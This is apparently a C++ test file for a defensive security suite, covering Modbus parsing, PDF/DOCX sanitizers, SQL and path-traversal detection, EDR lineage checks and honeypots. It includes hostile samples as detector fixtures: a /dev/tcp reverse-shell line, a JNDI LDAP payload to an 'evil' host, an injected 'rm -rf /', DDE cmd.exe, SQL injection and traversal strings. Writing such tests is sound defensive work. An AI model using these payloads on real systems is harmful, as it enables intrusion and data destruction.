#include <cmath>
#include <cstdint>
#include <cstring>
#include <iostream>
#include <limits>
#include <string>
#include <vector>

#include "modules/02_ueba/baseline_scorer.hpp"
#include "modules/02_ueba/behavior_matrix.hpp"
#include "modules/03_ndr/eta_fingerprinter.hpp"
#include "modules/03_ndr/flow_analyzer.hpp"
#include "modules/04_ids_ips/signature_matcher.hpp"
#include "modules/04_ids_ips/xdp_packet_dropper.hpp"
#include "modules/05_waf/api_logic_inspector.hpp"
#include "modules/06_edr/process_tracker.hpp"
#include "modules/07_epp_ngav/binary_pe_parser.hpp"
#include "modules/08_nac/vlan_isolator.hpp"
#include "modules/09_cwpp/container_watcher.hpp"
#include "modules/10_bad/mouse_keystroke_nn.hpp"
#include "modules/10_bad/tcp_fingerprinter.hpp"
#include "modules/11_rasp/memory_hook_guard.hpp"
#include "modules/11_rasp/sql_interceptor.hpp"
#include "modules/12_itdr/ad_privilege_audit.hpp"
#include "modules/13_ddos/syn_flood_guard.hpp"
#include "modules/13_ddos/udp_rate_limiter.hpp"
#include "modules/14_ato/geo_velocity_check.hpp"
#include "modules/14_ato/login_velocity.hpp"
#include "modules/15_ngfw/stateful_firewall.hpp"
#include "modules/16_cdr/docx_sanitizer.hpp"
#include "modules/16_cdr/pdf_sanitizer.hpp"
#include "modules/18_cps_sec/modbus_parser.hpp"
#include "modules/18_cps_sec/physics_validator.hpp"
#include "modules/19_swg/outbound_proxy.hpp"
#include "modules/20_fse/backdoor_scanner.hpp"
#include "modules/21_side_channel/em_noise_detector.hpp"
#include "modules/21_side_channel/power_trace_eval.hpp"
#include "modules/24_ztna/dynamic_trust_calc.hpp"
#include "modules/25_fdp/synthetic_id_filter.hpp"
#include "modules/26_ddp/decoy_plc_trap.hpp"
#include "modules/26_ddp/decoy_ssh_trap.hpp"
#include "modules/26_ddp/honey_token_monitor.hpp"

namespace {

int g_failures = 0;

void require_cond(bool cond, const char *label)
{
    if (!cond)
    {
        std::cerr << "[FAIL] " << label << std::endl;
        ++g_failures;
    }
    else
    {
        std::cout << "[PASS] " << label << std::endl;
    }
}

void append_le16(std::vector<uint8_t> &out, uint16_t v)
{
    out.push_back(static_cast<uint8_t>(v & 0xFF));
    out.push_back(static_cast<uint8_t>((v >> 8) & 0xFF));
}

void append_le32(std::vector<uint8_t> &out, uint32_t v)
{
    out.push_back(static_cast<uint8_t>(v & 0xFF));
    out.push_back(static_cast<uint8_t>((v >> 8) & 0xFF));
    out.push_back(static_cast<uint8_t>((v >> 16) & 0xFF));
    out.push_back(static_cast<uint8_t>((v >> 24) & 0xFF));
}

std::vector<uint8_t> make_zip_entry(const std::string &name, uint32_t comp_size, uint32_t uncomp_size)
{
    std::vector<uint8_t> buf;
    append_le32(buf, 0x04034b50U);
    append_le16(buf, 20);
    append_le16(buf, 0);
    append_le16(buf, 8);
    append_le16(buf, 0);
    append_le16(buf, 0);
    append_le32(buf, 0x12345678U);
    append_le32(buf, comp_size);
    append_le32(buf, uncomp_size);
    append_le16(buf, static_cast<uint16_t>(name.size()));
    append_le16(buf, 0);
    buf.insert(buf.end(), name.begin(), name.end());
    buf.resize(buf.size() + comp_size, 0x41);
    return buf;
}

} // namespace

int main()
{
    // 1. ModbusParser (18_cps_sec)
    {
        sentinel::modules::cps_sec::ModbusParser parser;
        const uint8_t valid_fc05[12] = {0x00, 0x07, 0x00, 0x00, 0x00, 0x06, 0x01, 0x05, 0x00, 0x10, 0xFF, 0x00};
        auto f_ok = parser.parse_mbap(valid_fc05, sizeof(valid_fc05));
        require_cond(f_ok.valid && f_ok.transaction_id == 7 && f_ok.function_code == 0x05 &&
                         f_ok.reference_address == 0x0010 && parser.is_write_function(f_ok.function_code),
                     "ModbusParser valid FC=0x05");

        const uint8_t truncated[12] = {0x00, 0x07, 0x00, 0x00, 0x00, 0x20, 0x01, 0x05, 0x00, 0x10, 0xFF, 0x00};
        require_cond(!parser.parse_mbap(truncated, sizeof(truncated)).valid, "ModbusParser rejects truncated MBAP length");

        const uint8_t bad_proto[8] = {0x00, 0x01, 0x00, 0x02, 0x00, 0x02, 0x01, 0x03};
        require_cond(!parser.parse_mbap(bad_proto, sizeof(bad_proto)).valid,
                     "ModbusParser rejects non-zero protocol ID");
    }

    // 2. PhysicsValidator (18_cps_sec)
    {
        sentinel::modules::cps_sec::PhysicsValidator pv;
        std::string viol;
        const double qnan = std::numeric_limits<double>::quiet_NaN();
        const double pinf = std::numeric_limits<double>::infinity();

        require_cond(pv.validate_chemical_tank_pressure(45.0, viol), "PhysicsValidator allows 45 PSI");
        require_cond(!pv.validate_chemical_tank_pressure(qnan, viol), "PhysicsValidator rejects NaN pressure");
        require_cond(!pv.validate_chemical_tank_pressure(pinf, viol), "PhysicsValidator rejects Inf pressure");
        require_cond(!pv.validate_chemical_tank_pressure(-10.0, viol), "PhysicsValidator rejects negative pressure");
        require_cond(!pv.validate_chemical_tank_pressure(2.0, viol), "PhysicsValidator rejects vacuum <5 PSI");
        require_cond(!pv.validate_chemical_tank_pressure(95.0, viol), "PhysicsValidator rejects overpressure >90 PSI");

        require_cond(pv.validate_turbine_rpm(1800.0, 2000.0, viol), "PhysicsValidator allows 1800->2000 RPM");
        require_cond(!pv.validate_turbine_rpm(1800.0, qnan, viol), "PhysicsValidator rejects NaN RPM");
        require_cond(!pv.validate_turbine_rpm(-5.0, 100.0, viol), "PhysicsValidator rejects negative RPM");
        require_cond(!pv.validate_turbine_rpm(3000.0, 3800.0, viol), "PhysicsValidator rejects overspeed RPM");
        require_cond(!pv.validate_turbine_rpm(100.0, 1800.0, viol), "PhysicsValidator rejects torque jump");
    }

    // 3. DynamicTrustCalculator (24_ztna)
    {
        sentinel::modules::ztna::DynamicTrustCalculator tc;
        require_cond(tc.get_score("new-node") == 100, "DynamicTrust baseline 100");
        require_cond(tc.evaluate_trust("", 0.1f) == 0, "DynamicTrust rejects empty device_id");
        require_cond(tc.evaluate_trust("plc-01", 0.90f) == 60, "DynamicTrust decays on high risk");
        require_cond(tc.evaluate_trust("plc-01", std::numeric_limits<float>::quiet_NaN()) == 0,
                     "DynamicTrust fails closed to 0 on NaN risk");
        require_cond(tc.evaluate_trust("plc-01", 0.10f) == 1, "DynamicTrust slowly recovers on clean input");
    }

    // 4. DDP Traps (26_ddp)
    {
        sentinel::modules::ddp::DecoyPLCTrap plc;
        std::string alert;
        require_cond(plc.handle_probe(502, "", alert), "DecoyPLCTrap catches port 502");
        require_cond(plc.handle_probe(80, "COTP_CONNECT", alert), "DecoyPLCTrap catches COTP");
        require_cond(!plc.handle_probe(443, "GET /index.html", alert), "DecoyPLCTrap ignores benign HTTPS");

        sentinel::modules::ddp::DecoySSHTrap ssh;
        require_cond(ssh.record_connection("10.240.0.99", 2222), "DecoySSHTrap traps port 2222");
        require_cond(!ssh.record_connection("10.240.0.99", 80), "DecoySSHTrap ignores port 80");
        for (int i = 0; i < 4150; ++i)
        {
            (void)ssh.record_connection("10.1." + std::to_string(i / 250) + "." + std::to_string(i % 250), 2222);
        }
        require_cond(ssh.trapped_attacker_count() == 4096, "DecoySSHTrap enforces 4096-IP cap");

        sentinel::modules::ddp::HoneyTokenMonitor htm;
        require_cond(!htm.check_token_access("", alert), "HoneyTokenMonitor ignores empty payload");
        require_cond(htm.check_token_access("leaked AKIA_CANARY_HONEY_KEY in log", alert),
                     "HoneyTokenMonitor catches canary AWS key");
    }

    // 5. DDoS Guards (13_ddos)
    {
        sentinel::modules::ddos::SYNFloodGuard syn(5);
        double rate = 0.0;
        require_cond(!syn.evaluate_syn_packet("", rate), "SYNFloodGuard ignores empty IP");
        for (int i = 0; i < 5; ++i)
        {
            require_cond(!syn.evaluate_syn_packet("192.0.2.10", rate), "SYNFloodGuard allows within threshold");
        }
        require_cond(syn.evaluate_syn_packet("192.0.2.10", rate) && rate > 0.0,
                     "SYNFloodGuard triggers flood above threshold");

        sentinel::modules::ddos::UDPRateLimiter udp(1000, 100.0);
        require_cond(udp.check_packet("198.51.100.5", 500), "UDPRateLimiter allows first 500B");
        require_cond(udp.check_packet("198.51.100.5", 450), "UDPRateLimiter allows second 450B");
        require_cond(!udp.check_packet("198.51.100.5", 200), "UDPRateLimiter drops over-budget 200B");
        require_cond(!udp.check_packet("198.51.100.5", 1500), "UDPRateLimiter rejects >capacity packet");
        require_cond(!udp.check_packet("", 100), "UDPRateLimiter rejects empty IP");

        sentinel::modules::ddos::UDPRateLimiter udp_nan(1000, std::numeric_limits<double>::quiet_NaN());
        require_cond(udp_nan.check_packet("198.51.100.9", 1000), "UDPRateLimiter clamps NaN refill safely");
        require_cond(!udp_nan.check_packet("198.51.100.9", 1), "UDPRateLimiter does not refill with NaN rate");
    }

    // 6. PDF & DOCX Sanitizers (16_cdr)
    {
        sentinel::modules::cdr::PDFSanitizer pdf;
        const std::string benign_pdf = "%PDF-1.7\n1 0 obj << /Type /JSON /Name /JSession >> endobj\n%%EOF";
        auto r_ok = pdf.sanitize_pdf_stream(reinterpret_cast<const uint8_t *>(benign_pdf.data()), benign_pdf.size());
        require_cond(!r_ok.malicious_elements_found && r_ok.stripped_objects_count == 0,
                     "PDFSanitizer avoids false positive on /JSON");

        const std::string evil_pdf = "%PDF-1.7\n1 0 obj << /OpenAction 2 0 R /J#61vaScript (app.launchURL('x')) /J#53 (y) >>";
        auto r_bad = pdf.sanitize_pdf_stream(reinterpret_cast<const uint8_t *>(evil_pdf.data()), evil_pdf.size());
        const std::string cleaned(r_bad.clean_buffer.begin(), r_bad.clean_buffer.end());
        require_cond(r_bad.malicious_elements_found && r_bad.stripped_objects_count >= 3 &&
                         cleaned.find("#61") == std::string::npos && cleaned.find("/OpenAction") == std::string::npos,
                     "PDFSanitizer neutralizes #XX hex-obfuscated JS and OpenAction");

        const std::string non_pdf = "MZ_NOT_A_PDF_POLYGLOT";
        require_cond(pdf.sanitize_pdf_stream(reinterpret_cast<const uint8_t *>(non_pdf.data()), non_pdf.size()).malicious_elements_found,
                     "PDFSanitizer flags missing %PDF- magic");

        sentinel::modules::cdr::DOCXSanitizer docx;
        std::string finding;
        auto clean_zip = make_zip_entry("word/document.xml", 12, 24);
        require_cond(!docx.detect_vba_macros(clean_zip.data(), clean_zip.size(), finding),
                     "DOCXSanitizer allows clean ZIP entry");

        auto macro_zip = make_zip_entry("WORD/VBAProject.BIN", 16, 32);
        require_cond(docx.detect_vba_macros(macro_zip.data(), macro_zip.size(), finding),
                     "DOCXSanitizer detects case-varied vbaProject.bin inside ZIP header");

        auto bomb_zip = make_zip_entry("word/media/img.bin", 100, 200000);
        require_cond(docx.detect_vba_macros(bomb_zip.data(), bomb_zip.size(), finding),
                     "DOCXSanitizer flags >100x OOXML zip-bomb ratio");

        require_cond(docx.detect_dde_exploit("<w:instrText> D&#68;EAUTO   cmd.exe /c whoami </w:instrText>", finding),
                     "DOCXSanitizer catches XML-entity-obfuscated DDEAUTO");
        require_cond(!docx.detect_dde_exploit("<w:t>Annual Substation Safety Report</w:t>", finding),
                     "DOCXSanitizer allows benign XML");
    }

    // 7. SQLInterceptor (11_rasp)
    {
        sentinel::modules::rasp::SQLInterceptor sql;
        std::string viol;
        require_cond(sql.is_query_parameterized("SELECT id, name FROM nodes WHERE id = ?", viol),
                     "SQLInterceptor allows ? parameterized query");
        require_cond(sql.is_query_parameterized("SELECT * FROM users WHERE tenant = $1", viol),
                     "SQLInterceptor allows $1 parameterized query");
        require_cond(!sql.is_query_parameterized("SELECT * FROM users WHERE id = 1 OR 1=1", viol),
                     "SQLInterceptor blocks lowercase/inline OR 1=1");
        require_cond(!sql.is_query_parameterized("SELECT * FROM users WHERE id = '1' /*!UNION SELECT 1,2*/", viol),
                     "SQLInterceptor blocks /*!...*/ conditional SQL comment");
        require_cond(!sql.is_query_parameterized("SELECT * FROM users; DROP TABLE nodes;", viol),
                     "SQLInterceptor blocks stacked DROP TABLE");
        require_cond(!sql.is_query_parameterized("SELECT SLEEP(5)", viol),
                     "SQLInterceptor blocks blind SLEEP()");
        require_cond(!sql.is_query_parameterized("SELECT * FROM users WHERE id = 'unclosed", viol),
                     "SQLInterceptor blocks unclosed quote injection");
    }

    // 8. BackdoorScanner (20_fse)
    {
        sentinel::modules::fse::BackdoorScanner bs;
        std::string finding;

        std::vector<uint8_t> benign(256, 0x00);
        const std::string ok_str = "UEFI_FIRMWARE_SIGNED_VOLUME_OK";
        std::memcpy(benign.data(), ok_str.data(), ok_str.size());
        require_cond(!bs.scan_for_rootkit_signatures(benign.data(), benign.size(), finding),
                     "BackdoorScanner allows benign firmware image");

        std::vector<uint8_t> u16_buf(128, 0x00);
        const char *pat = "BlackLotus";
        for (size_t i = 0; i < 10; ++i)
        {
            u16_buf[20 + i * 2] = static_cast<uint8_t>(pat[i]);
            u16_buf[20 + i * 2 + 1] = 0x00;
        }
        require_cond(bs.scan_for_rootkit_signatures(u16_buf.data(), u16_buf.size(), finding),
                     "BackdoorScanner detects UTF-16LE BlackLotus signature");

        std::vector<uint8_t> pe(512, 0x00);
        pe[0] = 'M';
        pe[1] = 'Z';
        pe[60] = 0x80;
        pe[0x80] = 'P';
        pe[0x81] = 'E';
        pe[0x80 + 6] = 1;
        pe[0x80 + 20] = 0;
        const char *sec = ".smmhook";
        std::memcpy(pe.data() + 0x80 + 24, sec, 8);
        require_cond(bs.scan_for_rootkit_signatures(pe.data(), pe.size(), finding),
                     "BackdoorScanner detects rogue PE .smmhook section");

        std::vector<uint8_t> high_ent(8192);
        uint32_t rng = 0x9E3779B9U;
        for (size_t i = 0; i < high_ent.size(); ++i)
        {
            rng ^= rng << 13;
            rng ^= rng >> 17;
            rng ^= rng << 5;
            high_ent[i] = static_cast<uint8_t>(rng & 0xFF);
        }
        require_cond(bs.scan_for_rootkit_signatures(high_ent.data(), high_ent.size(), finding),
                     "BackdoorScanner detects >=7.85 bits/byte high-entropy packed blob");
    }

    // 9. SignatureMatcher & XDPPacketDropper (04_ids_ips)
    {
        sentinel::modules::ids_ips::SignatureMatcher sm;
        sm.register_signature({"SIG-LOW", "Low Weight Noise", 0, "JNDI", 0.25f});
        float w = 0.0f;
        std::string name;
        require_cond(sm.match(8080, "GET /?x=${JNDI:ldap://evil}", w, name) && w > 0.90f,
                     "SignatureMatcher returns highest-weight case-insensitive match");
        require_cond(!sm.match(80, "GET /health HTTP/1.1", w, name),
                     "SignatureMatcher ignores benign HTTP traffic");

        sentinel::modules::ids_ips::XDPPacketDropper dropper;
        require_cond(!dropper.enforce_drop("not_an_ip; rm -rf /"),
                     "XDPPacketDropper rejects malformed non-IP string");
        require_cond(dropper.enforce_drop("203.0.113.45") && dropper.is_dropped("203.0.113.45"),
                     "XDPPacketDropper enforces valid IPv4 denylist");
        require_cond(dropper.enforce_drop("2001:db8::1") && dropper.is_dropped("2001:db8::1"),
                     "XDPPacketDropper enforces valid IPv6 denylist");
        require_cond(dropper.active_drop_count() == 2,
                     "XDPPacketDropper tracks exact denylist count");
    }

    // 10. APILogicInspector (05_waf)
    {
        sentinel::modules::waf::APILogicInspector waf;
        require_cond(waf.detect_path_traversal("/static/%2E%2E%2Fetc/passwd"),
                     "APILogicInspector catches uppercase %2E%2E%2F");
        require_cond(waf.detect_path_traversal("/static/%252e%252e%252fetc/passwd"),
                     "APILogicInspector catches double-encoded %252e");
        require_cond(waf.detect_path_traversal("/api/..;/admin"),
                     "APILogicInspector catches matrix-param ..; traversal");
        require_cond(!waf.detect_path_traversal("/api/v1/fleet/nodes"),
                     "APILogicInspector allows clean API path");
        require_cond(waf.detect_bola_idor("/api/v1/users/42", "Bearer eyJhbGciOiJub25lIn0.e30."),
                     "APILogicInspector blocks alg:none JWT on user route");
        require_cond(!waf.detect_bola_idor("/api/v1/users/42", "Bearer eyJhbGciOiJFZERTQSJ9.valid_signed_payload"),
                     "APILogicInspector allows signed Bearer token");
    }

    // 11. ProcessTracker (06_edr)
    {
        sentinel::modules::edr::ProcessTracker pt;
        pt.register_process(100, 1, "nginx", "/usr/sbin/nginx");
        pt.register_process(101, 100, "python3", "python3 app.py");
        pt.register_process(102, 101, "bash", "bash -c id");
        std::string reason;
        require_cond(pt.is_suspicious_lineage(102, reason),
                     "ProcessTracker catches 2-hop nginx -> python3 -> bash");

        pt.register_process(200, 201, "sh", "sh -i");
        pt.register_process(201, 200, "helper", "helper");
        require_cond(!pt.is_suspicious_lineage(200, reason),
                     "ProcessTracker handles cyclic PID/PPID safely without hanging");

        pt.register_process(300, 1, "worker", "bash -c 'cat < /dev/tcp/10.0.0.1/4444'");
        require_cond(pt.is_suspicious_lineage(300, reason),
                     "ProcessTracker flags /dev/tcp/ reverse-shell cmdline");
    }

    // 12. BinaryPEParser (07_epp_ngav) & MemoryHookGuard (11_rasp)
    {
        sentinel::modules::epp_ngav::BinaryPEParser bp;
        std::string finding;

        std::vector<uint8_t> elf(64, 0x00);
        elf[0] = 0x7F; elf[1] = 'E'; elf[2] = 'L'; elf[3] = 'F';
        elf[4] = 2; elf[16] = 3; elf[18] = 0x3E;
        require_cond(bp.inspect_binary_header(elf.data(), elf.size(), finding) &&
                         finding.find("ELF64") != std::string::npos,
                     "BinaryPEParser parses ELF64 x86_64 header");

        std::vector<uint8_t> trunc_mz(64, 0x00);
        trunc_mz[0] = 'M'; trunc_mz[1] = 'Z'; trunc_mz[60] = 0x3C;
        require_cond(!bp.inspect_binary_header(trunc_mz.data(), trunc_mz.size(), finding),
                     "BinaryPEParser rejects truncated/non-PE MZ header safely");

        sentinel::modules::rasp::MemoryHookGuard mhg;
        const uint8_t one_ff[1] = {0xFF};
        require_cond(!mhg.detect_function_hook(one_ff, 1),
                     "MemoryHookGuard bounds-checks 1-byte 0xFF without OOB read");

        const uint8_t endbr_jmp[9] = {0xF3, 0x0F, 0x1E, 0xFA, 0xE9, 0x11, 0x22, 0x33, 0x44};
        require_cond(mhg.detect_function_hook(endbr_jmp, sizeof(endbr_jmp)),
                     "MemoryHookGuard catches 0xE9 hook placed after ENDBR64");

        const uint8_t clean_fn[8] = {0xF3, 0x0F, 0x1E, 0xFA, 0x55, 0x48, 0x89, 0xE5};
        require_cond(!mhg.detect_function_hook(clean_fn, sizeof(clean_fn)),
                     "MemoryHookGuard allows clean ENDBR64+prologue");
    }

    // 13. BehaviorMatrix & BaselineScorer (02_ueba)
    {
        sentinel::modules::ueba::BehaviorMatrix bm;
        bm.update_user("", 100.0, false);
        bm.update_user("alice", std::numeric_limits<double>::quiet_NaN(), false);
        bm.update_user("alice", -50.0, false);
        require_cond(bm.active_user_count() == 0, "BehaviorMatrix rejects empty ID, NaN, and negative bytes");

        for (int i = 0; i < 6; ++i)
        {
            bm.update_user("alice", 1000.0, false);
        }
        auto prof = bm.get_profile("alice");
        sentinel::modules::ueba::BaselineScorer bs;
        require_cond(std::abs(bs.calculate_anomaly(prof, std::numeric_limits<double>::quiet_NaN(), false) - 1.0f) < 1e-4f,
                     "BaselineScorer fails closed to 1.0 on NaN bytes");
        require_cond(bs.calculate_anomaly(prof, 6000.0, true) >= 0.85f,
                     "BaselineScorer flags off-hours + 6x volume spike");
        require_cond(bs.calculate_anomaly(prof, 1100.0, false) < 0.10f,
                     "BaselineScorer allows normal baseline traffic");
    }

    // 14. ETAFingerprinter & FlowAnalyzer (03_ndr)
    {
        sentinel::modules::ndr::ETAFingerprinter eta;
        require_cond(eta.compute_malware_probability({0.5f, std::numeric_limits<float>::quiet_NaN(), 0.5f, 0.5f}) >= 0.90f,
                     "ETAFingerprinter fails closed on NaN sequence");
        require_cond(eta.compute_malware_probability({0.20f, 0.205f, 0.20f, 0.198f}) >= 0.85f,
                     "ETAFingerprinter catches low-amplitude CV beacon");
        require_cond(eta.compute_malware_probability({0.10f, 0.90f, 0.35f, 0.72f}) < 0.25f,
                     "ETAFingerprinter passes high-variance normal traffic");

        sentinel::modules::ndr::FlowAnalyzer fa;
        blackbox::SecurityEvent ev_short{};
        ev_short.features = {0.5f};
        auto st = fa.extract_flow_stats(ev_short);
        require_cond(st.packet_count == 50 && std::isfinite(st.byte_count),
                     "FlowAnalyzer handles 1-element feature vector without OOB read");
        auto ten = fa.build_flow_tensor(st);
        require_cond(ten.size() == 32 && std::isfinite(ten[0]),
                     "FlowAnalyzer builds 32-ch finite tensor");
    }

    // 15. GeoVelocityCheck & LoginVelocityTracker (14_ato)
    {
        sentinel::modules::ato::GeoVelocityCheck geo;
        double speed = 0.0;
        require_cond(!geo.is_impossible_travel("bob", 40.7128, -74.0060, speed),
                     "GeoVelocityCheck records initial New York login");
        require_cond(geo.is_impossible_travel("bob", 35.6762, 139.6503, speed) && speed > 950.0,
                     "GeoVelocityCheck catches simultaneous NY -> Tokyo login (bypass fixed)");
        require_cond(geo.is_impossible_travel("bob", 95.0, 0.0, speed),
                     "GeoVelocityCheck fails closed on invalid latitude >90");

        sentinel::modules::ato::LoginVelocityTracker lv;
        require_cond(!lv.check_velocity("bob", "198.51.100.7", false),
                     "LoginVelocityTracker ignores successful logins");
        bool stuffed = false;
        for (int i = 0; i < 11; ++i)
        {
            stuffed = lv.check_velocity("user_" + std::to_string(i), "198.51.100.7", true);
        }
        require_cond(stuffed, "LoginVelocityTracker flags >10 IP failures as credential stuffing");
    }

    // 16. VLANIsolator (08_nac) & ContainerWatcher (09_cwpp)
    {
        sentinel::modules::nac::VLANIsolator nac(999);
        std::string act;
        require_cond(!nac.isolate_device("not_a_mac_or_ip", act),
                     "VLANIsolator rejects invalid MAC/IP string");
        require_cond(nac.isolate_device("00:11:22:33:44:55", act) && nac.is_isolated("00:11:22:33:44:55"),
                     "VLANIsolator isolates valid MAC address");
        require_cond(nac.restore_device("00:11:22:33:44:55") && !nac.is_isolated("00:11:22:33:44:55"),
                     "VLANIsolator restores isolated device");

        sentinel::modules::cwpp::ContainerWatcher cw;
        uint32_t total = 99;
        require_cond(!cw.record_anomaly("", total) && total == 0,
                     "ContainerWatcher rejects empty container ID");
        cw.track_container("ctr-priv", "busybox", true);
        require_cond(cw.record_anomaly("ctr-priv", total) && total == 3,
                     "ContainerWatcher weights privileged container anomaly (+1 init, +2 hit)");
    }

    // 17. MouseKeystrokeNN & TCPFingerprinter (10_bad)
    {
        sentinel::modules::bad::MouseKeystrokeNN mknn;
        require_cond(mknn.evaluate_bot_probability({0.0f, 1.0f, std::numeric_limits<float>::quiet_NaN(), 3.0f, 4.0f, 5.0f}) >= 0.95f,
                     "MouseKeystrokeNN fails closed on NaN trajectory");
        require_cond(mknn.evaluate_bot_probability({0.0f, 1.0f, 2.0f, 3.0f, 4.0f, 5.0f}) >= 0.95f,
                     "MouseKeystrokeNN catches zero-jitter linear bot");
        require_cond(mknn.evaluate_bot_probability({0.0f, 0.2f, 1.4f, 1.5f, 3.8f, 4.1f, 7.0f}) < 0.10f,
                     "MouseKeystrokeNN passes natural high-entropy human motion");

        sentinel::modules::bad::TCPFingerprinter tfp;
        require_cond(tfp.is_automated_scanner(1024, 1460, 64), "TCPFingerprinter catches ZMap/Masscan 1024/1460");
        require_cond(tfp.is_automated_scanner(29200, 64, 64), "TCPFingerprinter catches tiny MSS <128 probe");
        require_cond(!tfp.is_automated_scanner(64240, 1460, 64), "TCPFingerprinter allows standard Linux TCP stack");
    }

    // 18. ADPrivilegeAudit (12_itdr) & StatefulFirewall (15_ngfw)
    {
        sentinel::modules::itdr::ADPrivilegeAudit ad;
        std::string alert;
        require_cond(ad.audit_event(4728, "Domain Admins", "j_smith", alert),
                     "ADPrivilegeAudit catches Event 4728 Domain Admins");
        require_cond(ad.audit_event(4732, "DnsAdmins", "svc_x", alert),
                     "ADPrivilegeAudit catches Event 4732 DnsAdmins");
        require_cond(ad.audit_event(4672, "", "SYSTEM_ADMIN", alert),
                     "ADPrivilegeAudit catches Event 4672 case-insensitive ADMIN");
        require_cond(!ad.audit_event(4728, "Marketing_Users", "j_smith", alert),
                     "ADPrivilegeAudit ignores non-privileged group");

        sentinel::modules::ngfw::StatefulFirewall fw;
        sentinel::modules::ngfw::FlowKey fk{"10.240.0.101", "10.240.0.10", 51000, 502};
        std::string anom;
        require_cond(!fw.track_packet(fk, false, false, false, false, anom),
                     "StatefulFirewall blocks TCP NULL scan");
        require_cond(!fw.track_packet(fk, true, false, false, true, anom),
                     "StatefulFirewall blocks SYN-RST illegal combo");
        require_cond(!fw.track_packet(fk, false, false, true, false, anom),
                     "StatefulFirewall blocks unsolicited FIN scan");
        require_cond(fw.track_packet(fk, true, false, false, false, anom) &&
                         fw.track_packet(fk, false, true, false, false, anom),
                     "StatefulFirewall tracks SYN -> ACK -> ESTABLISHED");
        require_cond(!fw.track_packet(fk, true, false, false, false, anom),
                     "StatefulFirewall blocks SYN re-injection on ESTABLISHED flow");
    }

    // 19. OutboundProxy (19_swg)
    {
        sentinel::modules::swg::OutboundProxy proxy;
        std::string reason;
        require_cond(proxy.is_unauthorized_egress(80, "169.254.169.254", reason),
                     "OutboundProxy blocks cloud IMDS SSRF 169.254.169.254");
        require_cond(proxy.is_unauthorized_egress(9050, "203.0.113.1", reason),
                     "OutboundProxy blocks Tor SOCKS port 9050");
        require_cond(proxy.is_unauthorized_egress(443, "invalid_ip!!", reason),
                     "OutboundProxy rejects invalid destination IP literal");
        require_cond(!proxy.is_unauthorized_egress(443, "93.184.216.34", reason),
                     "OutboundProxy allows legitimate HTTPS IP egress");
    }

    // 20. EMNoiseDetector & PowerTraceEvaluator (21_side_channel)
    {
        sentinel::modules::side_channel::EMNoiseDetector em;
        std::vector<float> flat_em(16, 1.0f);
        require_cond(!em.detect_sema_leakage(flat_em, 25.0f),
                     "EMNoiseDetector allows flat noise spectrum");
        std::vector<float> nan_em(16, 1.0f);
        nan_em[4] = std::numeric_limits<float>::quiet_NaN();
        require_cond(em.detect_sema_leakage(nan_em, 25.0f),
                     "EMNoiseDetector fails closed on NaN bin");
        std::vector<float> spike_em(16, 0.01f);
        spike_em[8] = 50.0f;
        require_cond(em.detect_sema_leakage(spike_em, 25.0f),
                     "EMNoiseDetector catches >25 dB SEMA leakage spike");

        sentinel::modules::side_channel::PowerTraceEvaluator pte;
        float var = 0.0f;
        std::vector<float> clean_pw(16, 50.0f);
        require_cond(!pte.detect_dpa_anomaly(clean_pw, var),
                     "PowerTraceEvaluator allows steady power trace");
        std::vector<float> nan_pw(16, 50.0f);
        nan_pw[2] = std::numeric_limits<float>::quiet_NaN();
        require_cond(pte.detect_dpa_anomaly(nan_pw, var),
                     "PowerTraceEvaluator fails closed on NaN power sample");
        std::vector<float> glitch_pw(32, 50.0f);
        glitch_pw[0] = 51.0f;
        glitch_pw[10] = 160.0f; // High-sigma glitch spike even with moderate mean variance
        require_cond(pte.detect_dpa_anomaly(glitch_pw, var),
                     "PowerTraceEvaluator catches >6-sigma fault glitch pulse");
    }

    // 21. SyntheticIDFilter (25_fdp)
    {
        sentinel::modules::fdp::SyntheticIDFilter fdp;
        require_cond(fdp.evaluate_synthetic_risk({0.5f, std::numeric_limits<float>::quiet_NaN(), 0.2f, 0.1f}) >= 0.99f,
                     "SyntheticIDFilter fails closed to 1.0 on NaN feature");
        require_cond(fdp.evaluate_synthetic_risk({0.9f, -5.0f, 0.1f, 0.0f}) >= 0.0f,
                     "SyntheticIDFilter clamps negative input features safely >= 0.0");
        require_cond(fdp.evaluate_synthetic_risk({0.05f, 0.90f, 0.95f, 0.90f}) >= 0.95f,
                     "SyntheticIDFilter flags high-risk synthetic identity");
    }

    if (g_failures != 0)
    {
        std::cerr << "[-] TestModulesHardened FAILED checks: " << g_failures << std::endl;
        return 1;
    }
    std::cout << "[+] TestModulesHardened: ALL Wave D1-D6 module assertions PASSED." << std::endl;
    return 0;
}